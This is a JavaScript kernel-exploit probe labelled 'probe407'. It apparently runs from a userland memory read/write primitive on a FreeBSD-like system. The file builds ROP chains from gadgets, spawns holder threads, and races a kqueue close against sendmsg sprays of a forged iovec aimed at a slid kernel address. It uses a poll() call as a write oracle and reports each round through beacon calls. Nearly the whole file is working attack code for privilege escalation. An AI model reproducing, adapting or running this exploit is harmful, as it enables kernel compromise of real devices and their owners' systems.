// probe407 — main-thread burst/oracle (the sequence that gave 64/64) + gated
// holder threads that allocate chunks right after the close.
//
// R3: spawn NH holder threads (blocked on gate)
//     main: armC(kqC) -> close(kqC) -> sendto(gate, NH) -> armD(kqD)
//           -> nanosleep(20ms) -> pollD(kqD, non-blocking)
//     holders: recvfrom(gate) -> sendmsg(fake iovec) -> block (hold chunk)
// R4: poll(129) for the write oracle
const SYS = { kqueue: 362, kevent: 363, close: 6, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, recvfrom2: 29, nanosleep: 240, poll: 209 };
const K = 900, M = 64, BASE_NS = 100000, NH = 6, A_FIXED = 1897;
const P407_SOL_SOCKET = 0xffff, P407_SO_SNDBUF = 0x1001, P407_SO_SNDTIMEO = 0x1005, P407_MSG_DONTWAIT = 0x80;
const P407_THUNK0 = 0xffffffff80472868n, P407_MAXF0 = 0xffffffff83b60428n;
const P407_BIG = 129, P407_VAL = 128, P407_SLIDE = 0x5e220000n;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let sleep20 = 0, parkTs = 0, buf8 = 0, wakebuf = 0, gatefds = 0, tsZero = 0;
let pbig = 0;
let kqA = -1, kqC = -1, kqD = -1, sv0 = -1, sv1 = -1, gateRd = -1, gateWr = -1;
let basePoll = -2, post129 = -2, post129e = -1, late129 = -2, late129e = -1;
let armC = -2, closeC = -2, wake = -2, armD = -2, pollD = -2;
const thParams = [];
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillBurst() {
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * A_FIXED;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  const thunk = P407_THUNK0 + P407_SLIDE;
  const target = P407_MAXF0 + P407_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P407_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P407_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function gateRead(t, hb) {
  hb.push(t.pop_rax); hb.push(SYS.recvfrom2);
  hb.push(t.pop_rdi); hb.push(gateRd);
  hb.push(t.pop_rsi); hb.push(buf8);
  hb.push(t.pop_rdx); hb.push(1);
  hb.push(t.pop_rcx); hb.push(0);
  hb.push(t.pop_r8); hb.push(0);
  hb.push(t.pop_r9); hb.push(0);
  hb.push(t.syscall_wrapper);
}
function park(t, hb, hH) {
  const at = hb.length;
  hb.push(t.pop_rax); hb.push(SYS.nanosleep);
  hb.push(t.pop_rdi); hb.push(parkTs);
  hb.push(t.pop_rsi); hb.push(0);
  hb.push(t.syscall_wrapper);
  hb.push(t.pop_rsp); hb.push(hH + at * 8);
}
function makeThread(t, body) {
  const st = malloc(0x800);
  const param = malloc(0x68);
  const tl = malloc(0x40);
  const ct = malloc(8);
  const pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  return param;
}
function buildThreads(t) {
  for (let k = 0; k < NH; k++) {
    thParams.push(makeThread(t, (hb, hH) => {
      gateRead(t, hb);
      hb.push(t.pop_rax); hb.push(SYS.sendmsg);
      hb.push(t.pop_rdi); hb.push(sv0);
      hb.push(t.pop_rsi); hb.push(msg);
      hb.push(t.pop_rdx); hb.push(0);
      hb.push(t.syscall_wrapper);
      park(t, hb, hH);
    }));
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  sleep20 = malloc(16); parkTs = malloc(16); buf8 = malloc(8); wakebuf = malloc(16); gatefds = malloc(8); tsZero = malloc(16);
  pbig = malloc(P407_BIG * 8);
  write32(sndbuf, 1024);
  write64(timeo, 5n); write64(timeo + 8, 0n);
  write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, gatefds], tag: 'gatesp' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P407_SOL_SOCKET, P407_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P407_SOL_SOCKET, P407_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P407_MSG_DONTWAIT, 0, 0], tag: 'fillbig' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P407_BIG, 0], tag: 'basePoll' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); buildIov(); fillkev(chOri, M, 0x7000, tsLong);
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (thParams.length === 0) buildThreads(t);
    const plan = [];
    for (let k = 0; k < NH; k++) plan.push({ address: thrNew, args: [thParams[k], 0x68], tag: 'thr' + k });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' });
    plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [gateWr, wakebuf, NH, 0, 0, 0], tag: 'wake' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep20, 0], tag: 'sleep' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, tsZero], tag: 'pollD' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 4) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P407_BIG, 0], tag: 'post129' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P407_BIG, 0], tag: 'late129' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]);
    try {
      sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0);
      gateRd = read_uint32(read_memory(gatefds, 4, 's'), 0); gateWr = read_uint32(read_memory(gatefds + 4, 4, 's'), 0);
    } catch (x) {}
    return false;
  }
  if (R === 1) return false;
  if (R === 2) { basePoll = num(v[1]); beacon('P407CAL', `base=${basePoll}|a=${A_FIXED}`); return false; }
  if (R === 3) {
    armC = num(v[NH + 1]); closeC = num(v[NH + 2]); wake = num(v[NH + 3]);
    armD = num(v[NH + 4]); pollD = num(v[NH + 6]);
    beacon('P407B', `armC=${armC}|close=${closeC}|wake=${wake}|armD=${armD}|pollD=${pollD}|sv=${sv0},${sv1}|gate=${gateRd},${gateWr}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P407P', `post129=${post129}/${post129e}|pollD=${pollD}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P407LATE', `late=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P407', `a=${A_FIXED}|base=${basePoll}|armC=${armC}|close=${closeC}|wake=${wake}|armD=${armD}|pollD=${pollD}|post129=${post129}/${post129e}|late=${late129}/${late129e}`);
}
